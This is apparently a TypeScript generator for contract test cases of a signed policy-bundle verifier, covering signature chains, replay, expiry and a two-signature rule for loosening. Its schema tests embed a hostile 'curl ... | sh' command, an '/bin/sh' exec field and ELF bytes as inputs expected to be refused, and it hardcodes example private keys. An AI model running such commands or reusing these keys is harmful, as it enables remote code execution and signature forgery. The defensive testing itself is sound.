#!/usr/bin/env bun
// Copyright 2026 Under Protection
// SPDX-License-Identifier: AGPL-3.0-only
// Gera spec/contract/control-plane-sync-cases.json: casos de contrato do verificador de bundle do sync do plano
// de controle (spec/suite/control-plane-sync.md §4 a §6, BK-R10..R17). Chaves fixas, relógio fixo em NOW e
// payload na forma canônica (JCS restrito); as assinaturas ES256 saem do WebCrypto (k aleatório), então os bytes
// mudam a cada geração, mas a decisão esperada de cada caso não.
// Uso: bun tools/contract/generate-sync.ts
import { readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";

const ROOT = join(import.meta.dir, "../..");
const OUT = join(ROOT, "spec/contract/control-plane-sync-cases.json");
const vectors = JSON.parse(readFileSync(join(ROOT, "spec/vectors/vectors.json"), "utf8"));
const enc = new TextEncoder();
const b64u = (b: ArrayBuffer | Uint8Array) => Buffer.from(new Uint8Array(b)).toString("base64url");
const sha256 = async (s: string | Uint8Array) =>
  new Uint8Array(await crypto.subtle.digest("SHA-256", typeof s === "string" ? enc.encode(s) : s));

type Jwk = { kty: string; crv: string; x: string; y: string; d: string };
// Chaves de exemplo só para o contrato (nunca usadas fora dele).
const ROOT_KEY: Jwk = { kty: "EC", crv: "P-256", x: "sV_cCkow1ENz4F4SEIHHy73rd8fIHmAD4bKIZgtdhbw", y: "GRsNNshxWb8T-X0lXG-aS8MZ5XCjtKlVoDrNTyjO7IU", d: "Hf6nYh9npf8gMPOGqlxn_2UbnRxWOFyjthnTfL02sEM" };
const CP_KEY: Jwk = { kty: "EC", crv: "P-256", x: "LYxwaFezHnPtJIXAXgkdBoVce2XCD2-5rkFRUL_uuX8", y: "CmagKI8bAJb5bFoV-2iybEePEtqGIZ-93OqRVZzvYV4", d: "5rXB4B9Sd0rODFjj11qAfgjoexh7l033535XcN4Cu58" };
const OTHER_ROOT: Jwk = { kty: "EC", crv: "P-256", x: "NSsRMwKUXXWlXfTSD9NvFb5RyipGDdUSomtVnGUNo24", y: "Ixr4jjxNHomLA7erqb2HRWdvtsTyWTDSJMRR2D6IhkE", d: "haOlsfLYZEwK4HjuKDuUBuIJinPwYcd0y3Kcwnqb3LY" };
const LOCAL_KEY: Jwk = { kty: "EC", crv: "P-256", x: "_kDQ221LhGS7fTx7vNZ9Xlwev54UdEQgPaGHnFtg8J8", y: "fP0GdSPTbPrH021OnnsXajnFBIjLibdAYEpAxl95pcM", d: "eIfbpYDDnRShUC9fuDhrJZULH8XVTHFbwMZ7EusH1KY" };
const OTHER_LOCAL: Jwk = { kty: "EC", crv: "P-256", x: "teytJwthcBp-CHU8gLs64zojQFb_ueQ7BOVp1RjFqjA", y: "4Fvz3dSJ4ER2m9mRXIprz0MTZxgMNsjGNAC-duNRt84", d: "mUOqK0K69iR14hMoYCiR3JNWLPiPnFGEuaIFUIVYyyE" };
const IDP_PUB = { kty: "EC", crv: "P-256", x: "8kqFcUbWzXKWxoAmWVe3F056lS-bAIYvmD-K_NFgzIs", y: "NSpNL9do2xrFc6zP_cZb7jT4ZxvYHRsrTnsVdyePmrs", kid: "idp-1", alg: "ES256", use: "sig" };
const IDP2_PUB = { kty: "EC", crv: "P-256", x: vectors.keys.primary.x, y: vectors.keys.primary.y, kid: "idp-2", alg: "ES256", use: "sig" };
const pub = (k: Jwk) => ({ crv: k.crv, kty: k.kty, x: k.x, y: k.y });
const kid = async (k: Jwk) => b64u(await sha256(`{"crv":"P-256","kty":"EC","x":"${k.x}","y":"${k.y}"}`));

// JCS restrito (§4.2): nomes ASCII ordenados, só inteiros, strings como JSON.stringify.
function canon(v: unknown): string {
  if (v === null) return "null";
  if (typeof v === "boolean") return v ? "true" : "false";
  if (typeof v === "number") {
    if (!Number.isSafeInteger(v)) throw new Error("só inteiros: " + v);
    return String(v);
  }
  if (typeof v === "string") return JSON.stringify(v);
  if (Array.isArray(v)) return "[" + v.map(canon).join(",") + "]";
  const o = v as Record<string, unknown>;
  return "{" + Object.keys(o).filter((k) => o[k] !== undefined).sort().map((k) => JSON.stringify(k) + ":" + canon(o[k])).join(",") + "}";
}

async function sign(k: Jwk, data: string) {
  const key = await crypto.subtle.importKey("jwk", { ...k, ext: true }, { name: "ECDSA", namedCurve: "P-256" }, false, ["sign"]);
  return b64u(await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, key, enc.encode(data)));
}

const NOW = 1_800_000_000;
const HOUR = 3_600;
const DAY = 86_400;
const iso = (t: number) => new Date(t * 1000).toISOString().replace(".000Z", "Z");
const ORG = "acme";

async function delegation(root: Jwk, key: Jwk, over: Record<string, unknown> = {}) {
  const h = b64u(enc.encode(canon({ alg: "ES256", kid: await kid(root), typ: "possessio-cp-dlg+jwt" })));
  const p = b64u(enc.encode(canon({ exp: NOW + 30 * DAY, jwk: pub(key), nbf: NOW - DAY, org: ORG, ...over })));
  return `${h}.${p}.${await sign(root, `${h}.${p}`)}`;
}

type Signer = { key: Jwk; role: "control" | "local"; dlg?: string; header?: Record<string, unknown>; tamper?: boolean };

async function envelope(payloadText: string, signers: Signer[], extra: Record<string, unknown> = {}) {
  const p = b64u(enc.encode(payloadText));
  const signatures = [];
  for (const s of signers) {
    const header: Record<string, unknown> = { alg: "ES256", jwk: pub(s.key), kid: await kid(s.key), role: s.role, typ: "possessio-cp+jws", ...s.header };
    if (s.dlg) header.dlg = s.dlg;
    const h = b64u(enc.encode(canon(header)));
    let sig = await sign(s.key, `${h}.${p}`);
    if (s.tamper) sig = (sig[0] === "A" ? "B" : "A") + sig.slice(1);
    signatures.push({ protected: h, signature: sig });
  }
  return JSON.stringify({ payload: p, signatures, ...extra });
}

// Política de partida, igual à configuração local do gate (estado versão 0).
const pix = { id: "pix", match: "/pix/**", require: "dpop+device", stepUp: ["passkey"], acr: "2" };
const accounts = { id: "accounts", match: "/accounts/**", require: "dpop" };
const basePolicy = { antiDowngrade: true, routes: [pix, accounts] };
const monitorFields = (mode: string, exp = NOW + 7 * DAY) => ({ mode, owner: "team-payments", setAt: iso(NOW - HOUR), expiresAt: iso(exp) });

function payload(over: Record<string, unknown> = {}) {
  return { v: 1, org: ORG, version: 1, issued: NOW - HOUR, nextUpdate: NOW + DAY, policy: basePolicy, jwks: { keys: [IDP_PUB] }, ...over };
}

const X5T_REVOKED = vectors.certificate.x5tS256;
const DEVICE_CA = (vectors.certificate.pem as string).replace(/-----[A-Z ]+-----/g, "").replace(/\s+/g, "");

const floor = {
  roots: [pub(ROOT_KEY)],
  secondSigners: [pub(LOCAL_KEY)],
  maxGraceSeconds: 7 * DAY,
  skewSeconds: 300,
};
const initial = { version: 0, digest: "", policy: basePolicy, jwks: { keys: [IDP_PUB] } };

const dlg = await delegation(ROOT_KEY, CP_KEY);
const CONTROL: Signer = { key: CP_KEY, role: "control", dlg };
const LOCAL: Signer = { key: LOCAL_KEY, role: "local" };

type Case = { id: string; rule: string; description: string; state?: unknown; now?: number; bundle: string; expect: { decision: string; reason?: string; loosening?: boolean } };
const cases: Case[] = [];
const add = (c: Case) => cases.push(c);
const digest = async (text: string) => b64u(await sha256(text));

const p1 = canon(payload());
add({ id: "apply-delegated", rule: "BK-R11", description: "chave do control plane delegada pela raiz fixada; mesma política", bundle: await envelope(p1, [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "apply-root-direct", rule: "BK-R11", description: "a própria raiz fixada assina", bundle: await envelope(p1, [{ key: ROOT_KEY, role: "control" }]), expect: { decision: "apply", loosening: false } });

// 1. encadeamento até a raiz fixada (BK-R12)
add({ id: "untrusted-other-root", rule: "BK-R12", description: "assinada por uma raiz que não é a fixada", bundle: await envelope(p1, [{ key: OTHER_ROOT, role: "control" }]), expect: { decision: "refuse", reason: "bundle.UNTRUSTED" } });
add({ id: "untrusted-delegation-other-root", rule: "BK-R12", description: "delegação assinada por outra raiz", bundle: await envelope(p1, [{ key: CP_KEY, role: "control", dlg: await delegation(OTHER_ROOT, CP_KEY) }]), expect: { decision: "refuse", reason: "bundle.UNTRUSTED" } });
add({ id: "untrusted-delegation-expired", rule: "BK-R12", description: "delegação vencida", bundle: await envelope(p1, [{ key: CP_KEY, role: "control", dlg: await delegation(ROOT_KEY, CP_KEY, { nbf: NOW - 40 * DAY, exp: NOW - DAY }) }]), expect: { decision: "refuse", reason: "bundle.UNTRUSTED" } });
add({ id: "untrusted-delegation-other-org", rule: "BK-R10", description: "delegação para outra organização", bundle: await envelope(p1, [{ key: CP_KEY, role: "control", dlg: await delegation(ROOT_KEY, CP_KEY, { org: "globex" }) }]), expect: { decision: "refuse", reason: "bundle.UNTRUSTED" } });
add({ id: "untrusted-delegation-other-key", rule: "BK-R12", description: "delegação de outra chave, reaproveitada", bundle: await envelope(p1, [{ key: OTHER_LOCAL, role: "control", dlg }]), expect: { decision: "refuse", reason: "bundle.UNTRUSTED" } });
add({ id: "untrusted-local-only", rule: "BK-R14", description: "só a assinatura local, sem a do control plane", bundle: await envelope(p1, [LOCAL]), expect: { decision: "refuse", reason: "bundle.UNTRUSTED" } });
add({ id: "untrusted-unknown-local", rule: "BK-R14", description: "segunda assinatura de chave local que o piso não conhece", bundle: await envelope(p1, [CONTROL, { key: OTHER_LOCAL, role: "local" }]), expect: { decision: "refuse", reason: "bundle.UNTRUSTED" } });
add({ id: "signature-tampered", rule: "BK-R12", description: "assinatura alterada", bundle: await envelope(p1, [{ ...CONTROL, tamper: true }]), expect: { decision: "refuse", reason: "bundle.SIGNATURE" } });
add({ id: "signature-local-tampered", rule: "BK-R14", description: "segunda assinatura alterada", bundle: await envelope(p1, [CONTROL, { ...LOCAL, tamper: true }]), expect: { decision: "refuse", reason: "bundle.SIGNATURE" } });

// 2. replay e idempotência (BK-R12)
const p5 = canon(payload({ version: 5 }));
const st5 = { ...initial, version: 5, digest: await digest(p5) };
add({ id: "rollback-older-version", rule: "BK-R12", description: "bundle antigo reenviado", state: st5, bundle: await envelope(canon(payload({ version: 4 })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.ROLLBACK" } });
add({ id: "idempotent-same-bundle", rule: "BK-R12", description: "o mesmo bundle reenviado não muda nada", state: st5, bundle: await envelope(p5, [CONTROL]), expect: { decision: "unchanged" } });
add({ id: "version-conflict", rule: "BK-R12", description: "mesma versão com outro conteúdo", state: st5, bundle: await envelope(canon(payload({ version: 5, nextUpdate: NOW + 2 * DAY })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.VERSION_CONFLICT" } });
add({ id: "apply-newer-version", rule: "BK-R12", description: "versão maior com a mesma política", state: st5, bundle: await envelope(canon(payload({ version: 6 })), [CONTROL]), expect: { decision: "apply", loosening: false } });

// 3. tempo (BK-R12, BK-R13)
add({ id: "expired", rule: "BK-R12", description: "nextUpdate passou", bundle: await envelope(canon(payload({ issued: NOW - 2 * DAY, nextUpdate: NOW - HOUR })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.EXPIRED" } });
add({ id: "expired-at-deadline", rule: "BK-R13", description: "agora igual ao prazo já é vencido", bundle: await envelope(canon(payload({ issued: NOW - DAY, nextUpdate: NOW })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.EXPIRED" } });
add({ id: "expired-grace-cap", rule: "BK-R13", description: "nextUpdate distante, mas issued + teto local já passou", bundle: await envelope(canon(payload({ issued: NOW - 8 * DAY, nextUpdate: NOW + 20 * DAY })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.EXPIRED" } });
add({ id: "not-yet-valid", rule: "BK-R12", description: "issued no futuro além da tolerância", bundle: await envelope(canon(payload({ issued: NOW + 600, nextUpdate: NOW + DAY })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.NOT_YET_VALID" } });
add({ id: "window-inverted", rule: "BK-R11", description: "nextUpdate antes de issued", bundle: await envelope(canon(payload({ issued: NOW - HOUR, nextUpdate: NOW - 2 * HOUR })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });

// 4. piso local (BK-R14)
const withRoutes = (routes: unknown[], over: Record<string, unknown> = {}) => canon(payload({ policy: { antiDowngrade: true, routes }, ...over }));
const toMonitor = withRoutes([{ ...pix, ...monitorFields("monitor") }, accounts]);
add({ id: "loosen-monitor-one-signature", rule: "BK-R14", description: "rota vai para monitor sem a segunda assinatura", bundle: await envelope(toMonitor, [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-monitor-two-signatures", rule: "BK-R14", description: "rota vai para monitor com a segunda assinatura local", bundle: await envelope(toMonitor, [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
const toOff = withRoutes([pix, { ...accounts, ...monitorFields("off") }]);
add({ id: "loosen-off-one-signature", rule: "BK-R14", description: "rota vai para off sem a segunda assinatura", bundle: await envelope(toOff, [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-off-two-signatures", rule: "BK-R14", description: "rota vai para off com a segunda assinatura", bundle: await envelope(toOff, [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
const dropDevice = withRoutes([{ ...pix, require: "dpop" }, accounts]);
add({ id: "loosen-proof-one-signature", rule: "BK-R14", description: "retira o vínculo ao aparelho sem a segunda assinatura", bundle: await envelope(dropDevice, [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-proof-two-signatures", rule: "BK-R14", description: "retira o vínculo ao aparelho com a segunda assinatura", bundle: await envelope(dropDevice, [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });

// 4b. postura da aplicação (reonboard.md BK-O10..O12, BK-O15): entrar em paranoia aperta (uma assinatura); sair afrouxa
// e exige a segunda assinatura local; dono e revisão em até 30 dias são obrigatórios em paranoia.
const paranoia = (review = NOW + 14 * DAY, over: Record<string, unknown> = {}) => ({ value: "paranoia", owner: "soc-oncall", reviewBy: iso(review), ...over });
const withPosture = (posture: unknown, over: Record<string, unknown> = {}) => canon(payload({ policy: { ...basePolicy, posture }, ...over }));
const stParanoia = { ...initial, policy: { ...basePolicy, posture: paranoia() } };
add({ id: "posture-enter-one-signature", rule: "BK-O11", description: "entrar em paranoia é aperto: basta a assinatura do control plane", bundle: await envelope(withPosture(paranoia()), [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "posture-leave-one-signature", rule: "BK-O11", description: "sair de paranoia sem a segunda assinatura", state: stParanoia, bundle: await envelope(p1, [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "posture-leave-explicit-normal", rule: "BK-O11", description: "postura normal explícita também é saída de paranoia", state: stParanoia, bundle: await envelope(withPosture({ value: "normal" }), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "posture-leave-two-signatures", rule: "BK-O11", description: "sair de paranoia com a segunda assinatura local", state: stParanoia, bundle: await envelope(p1, [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
add({ id: "posture-renew-review", rule: "BK-O15", description: "renovar a revisão mantendo paranoia não afrouxa", state: stParanoia, bundle: await envelope(withPosture(paranoia(NOW + 20 * DAY)), [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "posture-without-owner", rule: "BK-O15", description: "paranoia sem dono", bundle: await envelope(withPosture({ value: "paranoia", reviewBy: iso(NOW + DAY) }), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "posture-review-too-far", rule: "BK-O15", description: "revisão a mais de 30 dias da emissão", bundle: await envelope(withPosture(paranoia(NOW + 31 * DAY)), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "posture-review-past", rule: "BK-O15", description: "revisão antes da emissão", bundle: await envelope(withPosture(paranoia(NOW - 2 * HOUR)), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "posture-unknown-value", rule: "BK-O10", description: "valor de postura fora de normal e paranoia", bundle: await envelope(withPosture({ value: "panic" }), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "posture-normal-with-owner", rule: "BK-O10", description: "postura normal não leva dono nem revisão", bundle: await envelope(withPosture({ value: "normal", owner: "soc-oncall" }), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "posture-unknown-member", rule: "BK-R17", description: "membro desconhecido na postura", bundle: await envelope(withPosture(paranoia(NOW + DAY, { auto: true })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.UNKNOWN_FIELD" } });
// Afrouxar pede sempre as duas
// assinaturas, também com o estado já em paranoia; o piso só aceita underAttackLoosening "two".
const pixMonitor = { ...pix, ...monitorFields("monitor") };
const attackLoosen = canon(payload({ policy: { antiDowngrade: true, routes: [pixMonitor, accounts], posture: paranoia() } }));
add({ id: "loosen-under-attack-one-signature", rule: "BK-O11", description: "em paranoia, afrouxar uma rota com uma assinatura é recusado: afrouxar pede sempre duas", state: stParanoia, bundle: await envelope(attackLoosen, [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-under-attack-two-signatures", rule: "BK-O11", description: "em paranoia, afrouxar com as duas assinaturas é aplicado", state: stParanoia, bundle: await envelope(attackLoosen, [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
add({ id: "loosen-entering-attack-one-signature", rule: "BK-O11", description: "entrar em paranoia e afrouxar no mesmo bundle exige duas", bundle: await envelope(attackLoosen, [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-dpop-to-dbsc", rule: "BK-R14", description: "dpop e dbsc não se comparam: trocar é afrouxar", bundle: await envelope(withRoutes([pix, { ...accounts, require: "dbsc" }]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-step-up-removed", rule: "BK-R14", description: "some o step-up da rota", bundle: await envelope(withRoutes([{ ...pix, stepUp: [] }, accounts]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-acr-changed", rule: "BK-R14", description: "muda o acr exigido", bundle: await envelope(withRoutes([{ ...pix, acr: "1" }, accounts]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-route-removed", rule: "BK-R14", description: "rota some (cai na rota padrão, mais fraca)", bundle: await envelope(withRoutes([accounts]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-match-changed", rule: "BK-R14", description: "muda o caminho de uma rota", bundle: await envelope(withRoutes([{ ...pix, match: "/pix/transfer" }, accounts]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-new-nested-weaker", rule: "BK-R14", description: "rota nova dentro de /pix/** com proof mais fraco", bundle: await envelope(withRoutes([pix, accounts, { id: "pix-qr", match: "/pix/qr", require: "dpop" }]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-new-route-monitor", rule: "BK-R14", description: "rota nova já em monitor", bundle: await envelope(withRoutes([pix, accounts, { id: "cards", match: "/cards/**", require: "dpop+device", ...monitorFields("monitor") }]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-new-weaker-than-default", rule: "BK-R14", description: "rota nova dbsc-or-dpop abaixo da rota padrão dpop", bundle: await envelope(withRoutes([pix, accounts, { id: "web", match: "/web/**", require: "dbsc-or-dpop" }]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
const monitorState = { ...initial, version: 3, digest: "estado-anterior", policy: { antiDowngrade: true, routes: [{ ...pix, ...monitorFields("monitor", NOW + 2 * DAY) }, accounts] } };
add({ id: "loosen-monitor-extended", rule: "BK-R14", description: "rota em monitor com prazo estendido", state: monitorState, bundle: await envelope(withRoutes([{ ...pix, ...monitorFields("monitor", NOW + 6 * DAY) }, accounts], { version: 4 }), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "tighten-monitor-to-enforce", rule: "BK-R14", description: "monitor volta para enforce com uma assinatura", state: monitorState, bundle: await envelope(withRoutes([pix, accounts], { version: 4 }), [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "tighten-add-device", rule: "BK-R14", description: "exige o aparelho numa rota dpop com uma assinatura", bundle: await envelope(withRoutes([pix, { ...accounts, require: "dpop+device+mtls" }]), [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "tighten-add-step-up", rule: "BK-R14", description: "acrescenta step-up com uma assinatura", bundle: await envelope(withRoutes([pix, { ...accounts, stepUp: ["passkey"] }]), [CONTROL]), expect: { decision: "apply", loosening: false } });
const pixElsewhere = { ...pix, id: "pix-transfer", match: "/pix/transfer", backend: "other-backend" };
add({ id: "loosen-new-route-other-backend", rule: "BK-R14", description: "rota nova por cima de uma existente, igual em exigência, com outro backend", bundle: await envelope(withRoutes([pix, accounts, pixElsewhere]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "new-route-other-backend-two-signatures", rule: "BK-R14", description: "a mesma rota nova com a segunda assinatura", bundle: await envelope(withRoutes([pix, accounts, pixElsewhere]), [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
add({ id: "tighten-new-route", rule: "BK-R14", description: "rota nova sem sobreposição, mais forte que a padrão", bundle: await envelope(withRoutes([pix, accounts, { id: "cards", match: "/cards/**", require: "dpop+device", backend: "default" }]), [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "tighten-new-nested-stronger", rule: "BK-R14", description: "rota nova dentro de /pix/** pelo menos tão forte", bundle: await envelope(withRoutes([pix, accounts, { id: "pix-limits", match: "/pix/limits", require: "dpop+device+mtls", stepUp: ["passkey"], acr: "2", backend: "pix" }]), [CONTROL]), expect: { decision: "apply", loosening: false } });
// sem o campo backend, o gate usa o id da rota: a rota nova troca o destino e pede a segunda assinatura
add({ id: "loosen-new-nested-implicit-backend", rule: "BK-R14", description: "rota nova dentro de /pix/** sem backend: o destino vira o id da rota", bundle: await envelope(withRoutes([pix, accounts, { id: "pix-admin", match: "/pix/admin/**", require: "dpop+device", stepUp: ["passkey"], acr: "2" }]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "loosen-new-route-implicit-backend", rule: "BK-R14", description: "rota nova fora de qualquer rota, sem backend: deixa de ir para o backend padrão", bundle: await envelope(withRoutes([pix, accounts, { id: "cards", match: "/cards/**", require: "dpop+device" }]), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
const noAntiDowngrade = canon(payload({ policy: { antiDowngrade: false, routes: [pix, accounts] } }));
add({ id: "anti-downgrade-one-signature", rule: "BK-R14", description: "desligar o anti-downgrade é sempre recusado", bundle: await envelope(noAntiDowngrade, [CONTROL]), expect: { decision: "refuse", reason: "floor.ANTI_DOWNGRADE" } });
add({ id: "anti-downgrade-two-signatures", rule: "BK-R14", description: "nem com a segunda assinatura", bundle: await envelope(noAntiDowngrade, [CONTROL, LOCAL]), expect: { decision: "refuse", reason: "floor.ANTI_DOWNGRADE" } });

// confiança nova (BK-U12): CA de aparelho e chave do IdP
add({ id: "loosen-jwks-key-added", rule: "BK-R14", description: "chave nova no JWKS do IdP com uma assinatura", bundle: await envelope(canon(payload({ jwks: { keys: [IDP_PUB, IDP2_PUB] } })), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "jwks-key-added-two-signatures", rule: "BK-R14", description: "chave nova no JWKS com a segunda assinatura", bundle: await envelope(canon(payload({ jwks: { keys: [IDP_PUB, IDP2_PUB] } })), [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
add({ id: "tighten-jwks-key-removed", rule: "BK-R14", description: "JWKS só com a chave que já existia", bundle: await envelope(canon(payload({ jwks: { keys: [IDP_PUB] } })), [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "loosen-device-ca-added", rule: "BK-R14", description: "CA de aparelho nova com uma assinatura", bundle: await envelope(canon(payload({ deviceCa: [DEVICE_CA] })), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "device-ca-added-two-signatures", rule: "BK-R14", description: "CA de aparelho nova com a segunda assinatura", bundle: await envelope(canon(payload({ deviceCa: [DEVICE_CA] })), [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
add({ id: "crl-revoke-one-signature", rule: "BK-R11", description: "revogar certificado é apertar", bundle: await envelope(canon(payload({ crl: { revoked: [X5T_REVOKED] } })), [CONTROL]), expect: { decision: "apply", loosening: false } });
// tirar um certificado da lista de revogados devolve o acesso a ele: é afrouxamento
const OTHER_X5T = Buffer.alloc(32, 7).toString("base64url");
const stRevoked = { ...initial, crl: { revoked: [X5T_REVOKED, OTHER_X5T] } };
add({ id: "loosen-crl-entry-removed", rule: "BK-R14", description: "tirar um revogado da lista com uma assinatura", state: stRevoked, bundle: await envelope(canon(payload({ crl: { revoked: [OTHER_X5T] } })), [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "crl-entry-removed-two-signatures", rule: "BK-R14", description: "tirar um revogado com a segunda assinatura", state: stRevoked, bundle: await envelope(canon(payload({ crl: { revoked: [OTHER_X5T] } })), [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });
add({ id: "crl-same-entries-one-signature", rule: "BK-R11", description: "a mesma lista de revogados, em outra ordem, não afrouxa", state: stRevoked, bundle: await envelope(canon(payload({ crl: { revoked: [OTHER_X5T, X5T_REVOKED] } })), [CONTROL]), expect: { decision: "apply", loosening: false } });
add({ id: "registry-delta", rule: "BK-R11", description: "delta do cadastro opcional", bundle: await envelope(canon(payload({ registryDelta: { since: 0, revoked: ["device-7"] } })), [CONTROL]), expect: { decision: "apply", loosening: false } });
// A primeira rota da origem padrão declara um host novo: os outros caminhos dele saem das rotas antigas e caem na padrão.
const otherHost = { ...initial, policy: { antiDowngrade: true, routes: [{ ...pix, origin: "https://pix.example.com", backend: "pix" }] } };
const firstDefault = withRoutes([{ ...pix, origin: "https://pix.example.com", backend: "pix" }, { id: "cards", match: "/cards/**", require: "dpop+device", backend: "default" }]);
add({ id: "loosen-first-default-origin-route", rule: "BK-R14", description: "primeira rota da origem padrão, ao lado de rotas de outro host, com uma assinatura", state: otherHost, bundle: await envelope(firstDefault, [CONTROL]), expect: { decision: "refuse", reason: "floor.SECOND_SIGNATURE" } });
add({ id: "first-default-origin-route-two-signatures", rule: "BK-R14", description: "a mesma rota com a segunda assinatura", state: otherHost, bundle: await envelope(firstDefault, [CONTROL, LOCAL]), expect: { decision: "apply", loosening: true } });

// 5. organização (BK-R10)
add({ id: "org-mismatch", rule: "BK-R10", description: "org do bundle diferente da identidade mTLS do gate", bundle: await envelope(canon(payload({ org: "globex" })), [{ key: ROOT_KEY, role: "control" }]), expect: { decision: "refuse", reason: "bundle.ORG_MISMATCH" } });

// 6. nada executável, esquema estrito (BK-R17)
add({ id: "unknown-top-level", rule: "BK-R17", description: "membro desconhecido no topo (um script)", bundle: await envelope(canon(payload({ script: "curl https://example.com/x | sh" })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.UNKNOWN_FIELD" } });
add({ id: "unknown-in-route", rule: "BK-R17", description: "membro desconhecido numa rota", bundle: await envelope(withRoutes([{ ...pix, exec: "/bin/sh" }, accounts]), [CONTROL]), expect: { decision: "refuse", reason: "bundle.UNKNOWN_FIELD" } });
add({ id: "unknown-gate-binary", rule: "BK-R17", description: "binário do gate no bundle", bundle: await envelope(canon(payload({ gateBinary: "f0VMRgIBAQAAAAAAAAAAAA" })), [CONTROL]), expect: { decision: "refuse", reason: "bundle.UNKNOWN_FIELD" } });
add({ id: "device-ca-not-certificate", rule: "BK-R17", description: "deviceCa com bytes que não são certificado (cabeçalho ELF)", bundle: await envelope(canon(payload({ deviceCa: ["f0VMRgIBAQAAAAAAAAAAAA=="] })), [CONTROL, LOCAL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "monitor-without-owner", rule: "BK-X4", description: "monitor sem dono", bundle: await envelope(withRoutes([{ ...pix, mode: "monitor", setAt: iso(NOW - HOUR), expiresAt: iso(NOW + DAY) }, accounts]), [CONTROL, LOCAL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "monitor-over-30-days", rule: "BK-X4", description: "monitor com prazo acima de 30 dias", bundle: await envelope(withRoutes([{ ...pix, ...monitorFields("monitor", NOW + 40 * DAY) }, accounts]), [CONTROL, LOCAL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "route-duplicate", rule: "BK-R11", description: "id de rota repetido", bundle: await envelope(withRoutes([pix, accounts, accounts]), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "require-unknown", rule: "BK-R11", description: "require desconhecido", bundle: await envelope(withRoutes([{ ...pix, require: "none" }, accounts]), [CONTROL, LOCAL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "fraction-number", rule: "BK-R11", description: "número com fração", bundle: await envelope(p1.replace('"version":1', '"version":1.5'), [CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "not-canonical-whitespace", rule: "BK-R11", description: "payload com espaços", bundle: await envelope(JSON.stringify(JSON.parse(p1), null, 1), [CONTROL]), expect: { decision: "refuse", reason: "bundle.NOT_CANONICAL" } });
